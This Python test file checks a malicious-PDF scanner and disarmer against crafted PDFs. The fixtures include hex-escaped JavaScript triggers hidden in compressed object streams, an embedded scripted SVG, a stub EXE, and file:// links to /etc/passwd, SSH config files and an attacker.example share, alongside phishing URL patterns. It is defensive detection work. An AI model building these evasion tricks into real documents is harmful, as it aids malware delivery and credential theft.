from __future__ import annotations

import io
import struct
import zlib

import fitz
import pikepdf
from production.onnx_engine import ONNXMalPDFScannerEngine
import pytest

from malpdf.cdr.engine import PDFDisarmer
from malpdf.cdr.fixtures import load_real_benign_bytes, load_real_threat_bytes
from malpdf.scanner.engine import MalPDFScannerEngine
from malpdf.scanner.forensic import is_file_scheme_uri, is_suspicious_uri
from malpdf.scanner.uri_lexical import (
    is_allowlisted_uri,
    is_bare_dual_use_hosted_uri,
    is_bare_public_shortener_uri,
    is_scorable_http_uri,
)

ALT_OR_GATE_URI = "https://xq92-m4k1p.top/k81/d/index.php?e=1"
GATED_FUSION_URI = "http://www.ns4.site"


@pytest.fixture(scope="module")
def engines() -> tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine]:
    return MalPDFScannerEngine(device="cpu"), ONNXMalPDFScannerEngine()


def _mutate_benign_pdf(edit, *, min_pages: int = 1, object_streams: bool = False) -> bytes:
    raw_base = load_real_benign_bytes()
    with pikepdf.open(io.BytesIO(raw_base)) as pdf:
        while len(pdf.pages) < min_pages:
            with pikepdf.open(io.BytesIO(raw_base)) as extra_src:
                pdf.pages.extend(extra_src.pages)
        edit(pdf)
        buf = io.BytesIO()
        pdf.save(
            buf,
            object_stream_mode=(
                pikepdf.ObjectStreamMode.generate if object_streams else pikepdf.ObjectStreamMode.disable
            ),
        )
        return buf.getvalue()


def _append_page_stream(pdf: pikepdf.Pdf, page_obj: pikepdf.Dictionary, raw_ops: bytes) -> None:
    extra = pdf.make_indirect(pdf.make_stream(raw_ops))
    contents = page_obj.get("/Contents")
    if isinstance(contents, pikepdf.Array):
        contents.append(extra)
    elif contents is not None:
        page_obj.Contents = pikepdf.Array([contents, extra])
    else:
        page_obj.Contents = extra


def _assert_cdr_integrity(raw_bytes: bytes, cleaned_bytes: bytes, audit) -> None:
    assert audit.is_sanitized is True
    assert not audit.quarantine_recommended
    assert len(cleaned_bytes) > 0.8 * len(raw_bytes)
    with (
        fitz.open(stream=raw_bytes, filetype="pdf") as before,
        fitz.open(stream=cleaned_bytes, filetype="pdf") as after,
    ):
        assert len(before) == len(after) == audit.original_pages == audit.sanitized_pages
        orig_text = "\n".join(page.get_text("text") for page in before).strip()
        clean_text = "\n".join(page.get_text("text") for page in after).strip()
        assert len(orig_text) > 0
        assert clean_text == orig_text


def _build_valid_minimal_sfnt() -> bytes:
    head = bytearray(54)
    struct.pack_into(">IIIIHH", head, 0, 0x00010000, 0x00010000, 0, 0x5F0F3CF5, 0, 1000)
    struct.pack_into(">hhhhHHhhh", head, 36, 0, 0, 500, 500, 0, 8, 2, 0, 0)
    maxp = struct.pack(">IH", 0x00005000, 1)
    tables = [(b"head", bytes(head)), (b"maxp", maxp)]
    num_tables = len(tables)
    header = struct.pack(">IHHHH", 0x00010000, num_tables, 32, 1, 0)
    offset = 12 + num_tables * 16
    directory = bytearray()
    body = bytearray()
    for tag, data in tables:
        padded = data + b"\x00" * ((-len(data)) % 4)
        csum = sum(struct.unpack(f">{len(padded) // 4}I", padded)) & 0xFFFFFFFF
        directory.extend(struct.pack(">4sIII", tag, csum, offset, len(data)))
        body.extend(padded)
        offset += len(padded)
    return header + bytes(directory) + bytes(body)


def test_hex_escaped_trigger_lexical_precision_vs_objstm_and_evasion(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    def add_benign_objstm_and_font_space(pdf: pikepdf.Pdf) -> None:
        pdf.Root.OpenAction = pikepdf.Array([pdf.pages[0].obj, pikepdf.Name.Fit])
        ef_stream = pdf.make_stream(b'<?xml version="1.0" encoding="utf-8"?><rfc number="9000"/>')
        ef_stream["/Type"] = pikepdf.Name.EmbeddedFile
        fs = pdf.make_indirect(
            pikepdf.Dictionary(
                Type=pikepdf.Name.Filespec,
                F="rfc9000.xml",
                UF="rfc9000.xml",
                EF=pikepdf.Dictionary(F=ef_stream),
            )
        )
        pdf.Root.Names = pikepdf.Dictionary(EmbeddedFiles=pikepdf.Dictionary(Names=pikepdf.Array(["rfc9000.xml", fs])))
        _append_page_stream(pdf, pdf.pages[0].obj, b"\nBT (Tutorial mentions /Open#41ction and /#4a#53) Tj ET\n")

    packed = _mutate_benign_pdf(add_benign_objstm_and_font_space, object_streams=True)
    assert b"/ObjStm" in packed
    with pikepdf.open(io.BytesIO(packed)) as check_pdf:
        check_pdf.Root["/NotePlaceholder"] = "ok"
        c0 = zlib.compressobj(level=0)
        stored_flate = c0.compress(b"BT (Benign Flate stream bytes /J#53 /Open#41ction) Tj ET") + c0.flush()
        st = check_pdf.make_stream(b"")
        st.write(stored_flate, filter=pikepdf.Name.FlateDecode)
        check_pdf.Root["/ExtraStream"] = check_pdf.make_indirect(st)
        buf = io.BytesIO()
        check_pdf.save(
            buf,
            object_stream_mode=pikepdf.ObjectStreamMode.disable,
            compress_streams=False,
            stream_decode_level=pikepdf.StreamDecodeLevel.none,
        )
    benign_escaped = buf.getvalue().replace(b"/NotePlaceholder", b"/Note#20Metadata", 1)
    assert b"/Note#20Metadata" in benign_escaped
    assert b"/J#53" in benign_escaped

    for eng in engines:
        for doc_bytes in (packed, benign_escaped):
            res = eng.scan_bytes(doc_bytes, explain=True)
            ev = res.forensic_dossier["evasion_unpack_audit"]
            assert ev["hex_escaped_triggers"] == []
            assert "JS" not in ev["recovered_hidden_triggers"]
            assert ev["hex_escaped_inspection_complete"] is True
            assert res.verdict == "BENIGN"

    # Positive 1: Outer syntax hex-escaped trigger (/OpenAction -> /#4fpenAction)
    def add_js_placeholder(pdf: pikepdf.Pdf) -> None:
        act = pdf.make_indirect(pikepdf.Dictionary(S=pikepdf.Name("/XXJavaScript"), TestJS='app.alert("hi");'))
        pdf.Root.XXOpenAction = act

    outer_raw = _mutate_benign_pdf(add_js_placeholder, object_streams=False)
    for src_tok, esc_tok in (
        (b"/XXOpenAction", b"/#4fpenAction"),
        (b"/XXJavaScript", b"/#4aavaScript"),
        (b"/TestJS", b"/#4a#53"),
    ):
        outer_raw = outer_raw.replace(src_tok, esc_tok, 1)

    for eng in engines:
        mal_outer = eng.scan_bytes(outer_raw, explain=True)
        assert mal_outer.verdict == "MALICIOUS"
        assert set(mal_outer.forensic_dossier["evasion_unpack_audit"]["hex_escaped_triggers"]) >= {
            "JS",
            "JavaScript",
            "OpenAction",
        }

    # Positive 2: Hex-escaped trigger hidden strictly inside compressed Flate /ObjStm
    def add_compressed_objstm_escaped(pdf_os: pikepdf.Pdf) -> None:
        inner_syntax = b'99 0 << /Type /Action /S /#4aavaScript /#4a#53 (app.alert("os");) >>'
        st = pdf_os.make_stream(b"")
        st.write(zlib.compress(inner_syntax), filter=pikepdf.Name.FlateDecode)
        st["/Type"] = pikepdf.Name.ObjStm
        st["/N"] = 1
        st["/First"] = 5
        pdf_os.Root["/StagedContainer"] = pdf_os.make_indirect(st)

    objstm_escaped_bytes = _mutate_benign_pdf(add_compressed_objstm_escaped, object_streams=False)
    assert b"/#4a#53" not in objstm_escaped_bytes
    assert b"/JavaScript" not in objstm_escaped_bytes

    for eng in engines:
        mal_os = eng.scan_bytes(objstm_escaped_bytes, explain=True)
        assert mal_os.verdict == "MALICIOUS"
        assert set(mal_os.forensic_dossier["evasion_unpack_audit"]["hex_escaped_triggers"]) >= {"JS", "JavaScript"}


def test_passive_embedded_files_vs_svg_script_exe_and_file_attachment(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    def make_embedded_pdf(filename: str, payload: bytes, *, add_file_annot: bool = False) -> bytes:
        def edit(pdf: pikepdf.Pdf) -> None:
            page0 = pdf.pages[0].obj
            annots = [
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([10, 10, 50, 50]),
                        A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=GATED_FUSION_URI),
                    )
                )
            ]
            ef_stream = pdf.make_stream(payload)
            ef_stream["/Type"] = pikepdf.Name.EmbeddedFile
            fs = pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Filespec,
                    F=filename,
                    UF=filename,
                    EF=pikepdf.Dictionary(F=ef_stream),
                )
            )
            pdf.Root.Names = pikepdf.Dictionary(EmbeddedFiles=pikepdf.Dictionary(Names=pikepdf.Array([filename, fs])))
            if add_file_annot:
                annots.append(
                    pdf.make_indirect(
                        pikepdf.Dictionary(
                            Type=pikepdf.Name.Annot,
                            Subtype=pikepdf.Name.FileAttachment,
                            Rect=pikepdf.Array([60, 10, 80, 30]),
                            FS=fs,
                        )
                    )
                )
            page0.Annots = pikepdf.Array(annots)

        return _mutate_benign_pdf(edit)

    rfc_xml_bytes = (
        b'<?xml version="1.0" encoding="utf-8"?>\n'
        b'<rfc xmlns:xi="http://www.w3.org/2001/XInclude" version="3" ipr="trust200902" docName="draft-ietf-quic-transport-34"><front/></rfc>\n'
    )
    benign_rfc = make_embedded_pdf("rfc9000.xml", rfc_xml_bytes)
    for eng in engines:
        ing = eng.ingestion.ingest(benign_rfc)
        assert ing["structural_audit"]["verified_passive_embedded_files"] is True
        res = eng.scan_bytes(benign_rfc, explain=False)
        assert res.verdict == "BENIGN"
        assert res.forensic_dossier["uri_ml_analysis"]["gated_fusion_triggered"] is False

    dtd_xml = make_embedded_pdf(
        "legacy.xml",
        b'<?xml version="1.0" encoding="utf-8"?>\n<!DOCTYPE rfc SYSTEM "rfc2629-xhtml.ent">\n<rfc><front/></rfc>\n',
    )
    svg_active = make_embedded_pdf(
        "diagram.svg",
        b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
    )
    exe_dropper = make_embedded_pdf("companion.exe", b"MZ\x90\x00\x03\x00\x00\x00PE\x00\x00")
    annot_attached = make_embedded_pdf("rfc9000.xml", rfc_xml_bytes, add_file_annot=True)

    for bad_raw in (dtd_xml, svg_active, exe_dropper, annot_attached):
        for eng in engines:
            bad_ing = eng.ingestion.ingest(bad_raw)
            assert bad_ing["structural_audit"]["verified_passive_embedded_files"] is False
            bad_res = eng.scan_bytes(bad_raw, explain=False)
            assert bad_res.verdict == "MALICIOUS"


def test_passive_rel_pdf_gotor_vs_shared_openaction_1page_and_unc(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    def add_rel_link_gotor(pdf: pikepdf.Pdf) -> None:
        pdf.pages[0].obj.Annots = pikepdf.Array(
            [
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([10, 10, 60, 30]),
                        A=pikepdf.Dictionary(
                            S=pikepdf.Name.GoToR,
                            F="supplement/appendix_a.pdf",
                            D=pikepdf.Array([0, pikepdf.Name.Fit]),
                        ),
                    )
                ),
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([70, 10, 120, 30]),
                        A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=GATED_FUSION_URI),
                    )
                ),
            ]
        )

    benign_4p = _mutate_benign_pdf(add_rel_link_gotor, min_pages=4)
    for eng in engines:
        assert eng.ingestion.ingest(benign_4p)["structural_audit"]["verified_passive_rel_pdf_gotor"] is True
        res = eng.scan_bytes(benign_4p, explain=False)
        assert res.verdict == "BENIGN"
        assert res.forensic_dossier["uri_ml_analysis"]["gated_fusion_triggered"] is False

    cleaned, audit = PDFDisarmer().sanitize_bytes(benign_4p, file_name="arxiv_rel_gotor.pdf")
    _assert_cdr_integrity(benign_4p, cleaned, audit)

    # 1-page PDF with identical /GoToR must stay MALICIOUS
    def trim_to_1_page_with_gotor(pdf: pikepdf.Pdf) -> None:
        del pdf.pages[1:]
        add_rel_link_gotor(pdf)

    one_page_gotor = _mutate_benign_pdf(trim_to_1_page_with_gotor, min_pages=1)
    for eng in engines:
        assert eng.ingestion.ingest(one_page_gotor)["structural_audit"]["verified_passive_rel_pdf_gotor"] is False
        res_1p = eng.scan_bytes(one_page_gotor, explain=False)
        assert res_1p.verdict == "MALICIOUS"

    # Shared indirect /GoToR referenced by BOTH /Link /A and /Root/OpenAction on 4-page PDF must stay MALICIOUS
    def add_shared_indirect_gotor(pdf: pikepdf.Pdf) -> None:
        shared = pdf.make_indirect(
            pikepdf.Dictionary(
                S=pikepdf.Name.GoToR,
                F="supplement/appendix_a.pdf",
                D=pikepdf.Array([0, pikepdf.Name.Fit]),
            )
        )
        pdf.pages[0].obj.Annots = pikepdf.Array(
            [
                pdf.make_indirect(
                    pikepdf.Dictionary(
                        Type=pikepdf.Name.Annot,
                        Subtype=pikepdf.Name.Link,
                        Rect=pikepdf.Array([10, 10, 60, 30]),
                        A=shared,
                    )
                )
            ]
        )
        pdf.Root.OpenAction = shared

    shared_oa_4p = _mutate_benign_pdf(add_shared_indirect_gotor, min_pages=4)
    for eng in engines:
        assert eng.ingestion.ingest(shared_oa_4p)["structural_audit"]["verified_passive_rel_pdf_gotor"] is False
        res_shared = eng.scan_bytes(shared_oa_4p, explain=False)
        assert res_shared.verdict == "MALICIOUS"


def test_uri_provenance_shortener_routing_disjoint_rules_and_file_cdr(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    pt_engine, ox_engine = engines
    scorer = pt_engine.uri_head

    # Schemeless bare email vs explicit @-spoofing HTTP URL
    assert is_scorable_http_uri("alice.researcher@csail.mit.edu") is False
    assert is_scorable_http_uri("http://alice.researcher@198.51.100.44/login") is True
    assert "credential_at_spoofing" in is_suspicious_uri("http://alice.researcher@198.51.100.44/login")[1]

    # Dual-use Google Forms with high path digits & SharePoint vs brand/lure abuse
    assert (
        is_bare_dual_use_hosted_uri("https://docs.google.com/forms/d/e/1FAIpQLSf12345678901234567890abcdef/viewform")
        is True
    )
    assert is_bare_dual_use_hosted_uri("https://usnistgov.sharepoint.com/:x:/s/ncoe/Ed123456789012") is True
    assert is_bare_dual_use_hosted_uri("https://docusign-login.sharepoint.com/sites/portal") is False
    assert is_allowlisted_uri("https://proceedings.mlr.press/v202/paper23a.html") is True
    assert is_allowlisted_uri("https://iclr.cc/virtual/2024/poster/18421") is True

    # Shortener source-gated routing & non-masking of co-occurring OR-gate URLs
    assert is_bare_dual_use_hosted_uri("https://bit.ly/3xAbCd") is False
    assert is_bare_public_shortener_uri("https://bit.ly/3xAbCd") is True
    assert (
        scorer.score_pdf_uris([{"raw_uri": "https://bit.ly/3xAbCd", "source": "annot_uri"}])["tier"] == "gated_fusion"
    )
    assert (
        scorer.score_pdf_uris(
            [{"raw_uri": "https://bit.ly/3xAbCd", "source": "flate_text_stream"}], qr_uris=["https://bit.ly/3xAbCd"]
        )["tier"]
        == "or_gate"
    )
    assert (
        scorer.score_pdf_uris([{"raw_uri": "https://bit.ly/3xAbCd", "source": "javascript_url"}])["tier"] == "or_gate"
    )
    mixed = scorer.score_pdf_uris(
        [
            {"raw_uri": "https://bit.ly/3xAbCd", "source": "annot_uri"},
            {"raw_uri": ALT_OR_GATE_URI, "source": "annot_uri"},
        ]
    )
    assert mixed["tier"] == "or_gate"
    assert mixed["top_url"] == ALT_OR_GATE_URI

    # Disjoint forensic rules: corporate brand roots, standards .zip, GitHub blob .js, cred endpoints
    for clean_u in (
        "https://www.googleapis.com/oauth2/v4/token",
        "https://research.google/pubs/pub48123/",
        "https://ai.google.dev/gemini-api/docs",
        "https://demo.docusign.net/restapi/v2",
        "https://outlook.office365.com/owa/",
        "https://www.itu.int/rec/dologin_pub.asp",
        "https://www.itu.int/rec/T-REC-H.264-202108.zip",
        "https://www.3gpp.org/ftp/Specs/archive/38_series/38.331/38331-i00.zip",
        "https://github.com/org/project/blob/main/src/index.js",
        "https://www.iana.org/assignments/oauth-parameters/oauth-token",
        "https://login.gov/help/",
        "https://multi-word-academic-conference-proceedings.org/papers",
        "file:///u/lai/TikZ/example/figure.tex",
    ):
        assert is_suspicious_uri(clean_u) == (False, []), f"Unexpected suspicious URI: {clean_u}"

    for bad_u, exp_reason in (
        ("https://paypal.storage.googleapis.com/signin/index.html", "brand_impersonation_host"),
        ("https://google-security.github.io/check", "brand_impersonation_host"),
        ("https://example.org/download/fixture.zip", "executable_payload_link"),
        ("https://www.itu.int/rec/T-REC.zip?redirect=https://evil.test", "executable_payload_link"),
        ("https://github.com/org/project/blob/main/src/index.js?raw=1", "executable_payload_link"),
        ("https://raw.githubusercontent.com/org/project/main/src/index.js", "executable_payload_link"),
        ("https://www.nist.gov/downloads/agent.exe", "executable_payload_link"),
        ("https://evil-portal.com/oauth-token", "credential_phishing_endpoint"),
        ("https://secure-auth-portal-verify-account.com/home", "lexical_phishing_host"),
        ("file://attacker.example/share/doc.txt", "dangerous_scheme"),
        ("file:///C:/Windows/System32/cmd.exe", "dangerous_scheme"),
        ("file:///etc/passwd", "dangerous_scheme"),
        ("file:///docs/%2e%2e/secret.txt", "dangerous_scheme"),
        ("file:///docs/%252e%252e/secret.txt", "dangerous_scheme"),
        ("file:///tmp/dropper.exe", "dangerous_scheme"),
    ):
        susp, rs = is_suspicious_uri(bad_u)
        assert susp is True and exp_reason in rs, f"Expected {exp_reason} on {bad_u}, got {rs}"

    # Prose-only .example .js vs /Annot .example .js
    prose_js = _mutate_benign_pdf(
        lambda pdf: _append_page_stream(pdf, pdf.pages[0].obj, b"\nBT (Load https://cdn.example/widget.js) Tj ET\n")
    )
    annot_and_prose_js = _mutate_benign_pdf(
        lambda pdf: (
            _append_page_stream(pdf, pdf.pages[0].obj, b"\nBT (Load https://cdn.example/widget.js) Tj ET\n"),
            pdf.pages[0].obj.__setitem__(
                "/Annots",
                pikepdf.Array(
                    [
                        pdf.make_indirect(
                            pikepdf.Dictionary(
                                Type=pikepdf.Name.Annot,
                                Subtype=pikepdf.Name.Link,
                                Rect=pikepdf.Array([10, 10, 50, 30]),
                                A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI="https://cdn.example/widget.js"),
                            )
                        )
                    ]
                ),
            ),
        )
    )
    assert pt_engine.scan_bytes(prose_js, explain=False).verdict == "BENIGN"
    assert ox_engine.scan_bytes(prose_js, explain=False).verdict == "BENIGN"
    assert pt_engine.scan_bytes(annot_and_prose_js, explain=False).verdict == "MALICIOUS"
    assert ox_engine.scan_bytes(annot_and_prose_js, explain=False).verdict == "MALICIOUS"

    # Local file:/// action is benign in passive docs AND stripped cleanly by CDR
    assert is_file_scheme_uri("file:///path/to/spec.txt") is True
    file_uri_pdf = _mutate_benign_pdf(
        lambda pdf: pdf.pages[0].obj.__setitem__(
            "/Annots",
            pikepdf.Array(
                [
                    pdf.make_indirect(
                        pikepdf.Dictionary(
                            Type=pikepdf.Name.Annot,
                            Subtype=pikepdf.Name.Link,
                            Rect=pikepdf.Array([10, 10, 60, 30]),
                            A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI="file:///path/to/spec.txt"),
                        )
                    )
                ]
            ),
        )
    )
    assert pt_engine.scan_bytes(file_uri_pdf, explain=False).verdict == "BENIGN"
    cleaned_f, audit_f = PDFDisarmer().sanitize_bytes(file_uri_pdf, file_name="rfc_file_uri.pdf")
    _assert_cdr_integrity(file_uri_pdf, cleaned_f, audit_f)
    with pikepdf.open(io.BytesIO(cleaned_f)) as c_pdf:
        for annot in c_pdf.pages[0].obj.get("/Annots") or []:
            act = annot.get("/A") if isinstance(annot, pikepdf.Dictionary) else None
            assert not (isinstance(act, pikepdf.Dictionary) and "/URI" in act)


def test_scoped_font_wrapper_recovery_and_corrupt_font_rejection(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    sfnt_bytes = _build_valid_minimal_sfnt()
    zlib_full = zlib.compress(sfnt_bytes)
    assert zlib_full[0] == 0x78  # Verifies CMF 0x78 passes corrected raw[1] & 0x20 FDICT check

    def attach_font_stream(raw_stream: bytes, *, font_key: str, filters, subtype: str | None = None) -> bytes:
        with pikepdf.open(io.BytesIO(load_real_benign_bytes())) as pdf:
            st = pdf.make_stream(b"")
            st.write(raw_stream, filter=filters)
            if subtype:
                st["/Subtype"] = pikepdf.Name(subtype)
            if font_key == "/FontFile2":
                st["/Length1"] = len(sfnt_bytes)
            fd_dict = pikepdf.Dictionary(
                Type=pikepdf.Name.FontDescriptor,
                FontName=pikepdf.Name("/TestSubsetFont"),
                Flags=32,
                FontBBox=pikepdf.Array([0, 0, 500, 500]),
                ItalicAngle=0,
                Ascent=500,
                Descent=0,
                CapHeight=500,
                StemV=80,
            )
            fd_dict[font_key] = pdf.make_indirect(st)
            font_obj = pdf.make_indirect(
                pikepdf.Dictionary(
                    Type=pikepdf.Name.Font,
                    Subtype=pikepdf.Name.TrueType if font_key == "/FontFile2" else pikepdf.Name.Type1,
                    BaseFont=pikepdf.Name("/TestSubsetFont"),
                    FontDescriptor=pdf.make_indirect(fd_dict),
                )
            )
            res = pdf.pages[0].obj.get("/Resources")
            if not isinstance(res, pikepdf.Dictionary):
                res = pikepdf.Dictionary()
                pdf.pages[0].obj.Resources = res
            fonts = res.get("/Font")
            if not isinstance(fonts, pikepdf.Dictionary):
                fonts = pikepdf.Dictionary()
                res["/Font"] = fonts
            fonts["/F99"] = font_obj
            buf = io.BytesIO()
            pdf.save(
                buf,
                object_stream_mode=pikepdf.ObjectStreamMode.disable,
                compress_streams=False,
                stream_decode_level=pikepdf.StreamDecodeLevel.none,
            )
            return buf.getvalue()

    # Benign 1: SFNT Flate with NUL alignment trailer
    flate_nul_pad = attach_font_stream(
        zlib_full + b"\x00" * 16, font_key="/FontFile2", filters=pikepdf.Name.FlateDecode
    )
    # Benign 2: SFNT Flate missing last 2 bytes of Adler-32 trailer (matching surviving 2-byte prefix)
    flate_missing_2_adler = attach_font_stream(zlib_full[:-2], font_key="/FontFile2", filters=pikepdf.Name.FlateDecode)
    # Benign 3: Type 1 ASCIIHex with PostScript 0000... cleartomark trailer after '>'
    t1_body = b"%!PS-AdobeFont-1.0: TestFont 001.001\ncurrentdict end\ncurrentfile eexec\n0000\ncleartomark\n"
    ahx_t1 = t1_body.hex().encode("ascii") + b">\n" + (b"0" * 64 + b"\n") * 2 + b"cleartomark\n"
    asciihex_t1_ok = attach_font_stream(ahx_t1, font_key="/FontFile", filters=pikepdf.Name.ASCIIHexDecode)
    flate_asciihex_t1_ok = attach_font_stream(
        zlib.compress(ahx_t1),
        font_key="/FontFile",
        filters=pikepdf.Array([pikepdf.Name.FlateDecode, pikepdf.Name.ASCIIHexDecode]),
    )

    for clean_font_pdf in (flate_nul_pad, flate_missing_2_adler, asciihex_t1_ok, flate_asciihex_t1_ok):
        for eng in engines:
            assert eng.ingestion.ingest(clean_font_pdf)["codec_anomalies"] == []
            res = eng.scan_bytes(clean_font_pdf, explain=False)
            assert res.verdict == "BENIGN"

    # Adversarial scanner-level wrapper tricks (bad Adler-32 prefix, arbitrary ASCIIHex trailer, fake /FontFile3 /OpenType text)
    bad_prefix = zlib_full[:-4] + bytes([zlib_full[-4] ^ 0xFF, zlib_full[-3] ^ 0xFF])
    flate_bad_adler = attach_font_stream(bad_prefix, font_key="/FontFile2", filters=pikepdf.Name.FlateDecode)
    ahx_bad = t1_body.hex().encode("ascii") + b">DEADBEEF_PAYLOAD"
    asciihex_t1_bad = attach_font_stream(ahx_bad, font_key="/FontFile", filters=pikepdf.Name.ASCIIHexDecode)
    flate_asciihex_t1_bad = attach_font_stream(
        zlib.compress(ahx_bad),
        font_key="/FontFile",
        filters=pikepdf.Array([pikepdf.Name.FlateDecode, pikepdf.Name.ASCIIHexDecode]),
    )
    fake_ot_zlib = zlib.compress(b"Plain text masquerading as OpenType font stream!" * 2)
    fontfile3_fake_ot = attach_font_stream(
        fake_ot_zlib[:-2], font_key="/FontFile3", filters=pikepdf.Name.FlateDecode, subtype="/OpenType"
    )
    for wrapper_trick_pdf in (flate_bad_adler, asciihex_t1_bad, flate_asciihex_t1_bad, fontfile3_fake_ot):
        for eng in engines:
            assert len(eng.ingestion.ingest(wrapper_trick_pdf)["codec_anomalies"]) >= 1
            assert eng.scan_bytes(wrapper_trick_pdf, explain=False).verdict == "MALICIOUS"

    # Unrecoverable corrupt font payloads fail closed in BOTH scanner AND CDR post-serialization reinspection
    flate_mid_trunc = attach_font_stream(zlib_full[:-10], font_key="/FontFile2", filters=pikepdf.Name.FlateDecode)
    flate_corrupt_sfnt = attach_font_stream(
        zlib.compress(b"CORRUPT_SFNT_HEADER_PAYLOAD" * 4), font_key="/FontFile2", filters=pikepdf.Name.FlateDecode
    )
    corrupt_t1_pdf = attach_font_stream(
        zlib.compress(b"CORRUPT_TYPE1_FONT_HEADER_PAYLOAD" * 4), font_key="/FontFile", filters=pikepdf.Name.FlateDecode
    )

    for bad_font_pdf in (flate_mid_trunc, flate_corrupt_sfnt, corrupt_t1_pdf):
        for eng in engines:
            assert len(eng.ingestion.ingest(bad_font_pdf)["codec_anomalies"]) >= 1
            bad_res = eng.scan_bytes(bad_font_pdf, explain=False)
            assert bad_res.verdict == "MALICIOUS"
        _, cdr_audit = PDFDisarmer().sanitize_bytes(bad_font_pdf, file_name="corrupt_font.pdf")
        assert cdr_audit.is_sanitized is False
        assert cdr_audit.quarantine_recommended is True


def test_maker_checker_concrete_edge_cases(
    engines: tuple[MalPDFScannerEngine, ONNXMalPDFScannerEngine],
) -> None:
    import re as _re

    from malpdf.scanner.forensic import is_suspicious_uri
    from malpdf.scanner.uri_head import URILexicalHeadScorer
    from malpdf.scanner.uri_lexical import uri_provenance_key

    pt_engine, ox_engine = engines
    scorer = URILexicalHeadScorer(prefer_onnx=False)

    # Encoded UNC, .com, and dotfile/extensionless local file URIs must fail closed
    assert is_suspicious_uri("file:///%2Ffiles.example/share/spec.txt")[0] is True
    assert is_suspicious_uri("file:///tmp/tool.com")[0] is True
    assert is_suspicious_uri("file:///home/reader/.ssh/config")[0] is True
    assert is_suspicious_uri("file:///usr/share/doc/rfc9000.txt")[0] is False

    # Provenance key normalizes scheme/host/default-port while keeping explicit '?' distinct
    assert uri_provenance_key("https://DOCS.EXAMPLE.NET:443/item") == "https://docs.example.net/item"
    assert uri_provenance_key("https://docs.example.net/item?") != uri_provenance_key("https://docs.example.net/item")

    # Case-mixed shortener URL across prose + QR must merge provenance and route to or_gate
    short_u_upper = "https://BIT.LY/3xAbCdEf9"
    short_u_lower = "https://bit.ly/3xAbCdEf9"
    if float(scorer.score_urls([short_u_lower])[0]) >= scorer.t_high:
        mixed_res = scorer.score_pdf_uris(
            [{"raw_uri": short_u_upper, "source": "flate_text_stream"}],
            qr_uris=[short_u_lower],
        )
        assert mixed_res["tier"] == "or_gate"
        assert mixed_res["top_url_vector"] == "qr_image"

    # XML onload, xml-stylesheet PI, .eps, missing-/EF Filespec, and 1-page attachment + GoToR must fail closed
    def make_ef_variant(mutate_fn) -> bytes:
        def edit(pdf: pikepdf.Pdf) -> None:
            pdf.pages[0].obj.Annots = pikepdf.Array(
                [
                    pdf.make_indirect(
                        pikepdf.Dictionary(
                            Type=pikepdf.Name.Annot,
                            Subtype=pikepdf.Name.Link,
                            Rect=pikepdf.Array([10, 10, 50, 50]),
                            A=pikepdf.Dictionary(S=pikepdf.Name.URI, URI=GATED_FUSION_URI),
                        )
                    )
                ]
            )
            mutate_fn(pdf)

        return _mutate_benign_pdf(edit)

    xml_onload = make_ef_variant(
        lambda pdf: pdf.Root.__setitem__(
            "/Names",
            pikepdf.Dictionary(
                EmbeddedFiles=pikepdf.Dictionary(
                    Names=pikepdf.Array(
                        [
                            "bad.xml",
                            pdf.make_indirect(
                                pikepdf.Dictionary(
                                    Type=pikepdf.Name.Filespec,
                                    F="bad.xml",
                                    UF="bad.xml",
                                    EF=pikepdf.Dictionary(
                                        F=pdf.make_stream(b'<?xml version="1.0"?><doc onload="run()"/>')
                                    ),
                                )
                            ),
                        ]
                    )
                )
            ),
        )
    )
    xml_pi_file = make_ef_variant(
        lambda pdf: pdf.Root.__setitem__(
            "/Names",
            pikepdf.Dictionary(
                EmbeddedFiles=pikepdf.Dictionary(
                    Names=pikepdf.Array(
                        [
                            "pi.xml",
                            pdf.make_indirect(
                                pikepdf.Dictionary(
                                    Type=pikepdf.Name.Filespec,
                                    F="pi.xml",
                                    UF="pi.xml",
                                    EF=pikepdf.Dictionary(
                                        F=pdf.make_stream(
                                            b'<?xml version="1.0"?><?xml-stylesheet type="text/xsl" href="file:///etc/passwd"?><doc/>'
                                        )
                                    ),
                                )
                            ),
                        ]
                    )
                )
            ),
        )
    )
    eps_ef = make_ef_variant(
        lambda pdf: pdf.Root.__setitem__(
            "/Names",
            pikepdf.Dictionary(
                EmbeddedFiles=pikepdf.Dictionary(
                    Names=pikepdf.Array(
                        [
                            "fig.eps",
                            pdf.make_indirect(
                                pikepdf.Dictionary(
                                    Type=pikepdf.Name.Filespec,
                                    F="fig.eps",
                                    UF="fig.eps",
                                    EF=pikepdf.Dictionary(F=pdf.make_stream(b"%!PS-Adobe-3.0 EPSF-3.0\nshowpage\n")),
                                )
                            ),
                        ]
                    )
                )
            ),
        )
    )
    missing_ef_entry = make_ef_variant(
        lambda pdf: pdf.Root.__setitem__(
            "/Names",
            pikepdf.Dictionary(
                EmbeddedFiles=pikepdf.Dictionary(
                    Names=pikepdf.Array(
                        [
                            "ok.xml",
                            pdf.make_indirect(
                                pikepdf.Dictionary(
                                    Type=pikepdf.Name.Filespec,
                                    F="ok.xml",
                                    UF="ok.xml",
                                    EF=pikepdf.Dictionary(F=pdf.make_stream(b'<?xml version="1.0"?><ok/>')),
                                )
                            ),
                            "ext.xml",
                            pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Filespec, F="ext.xml")),
                        ]
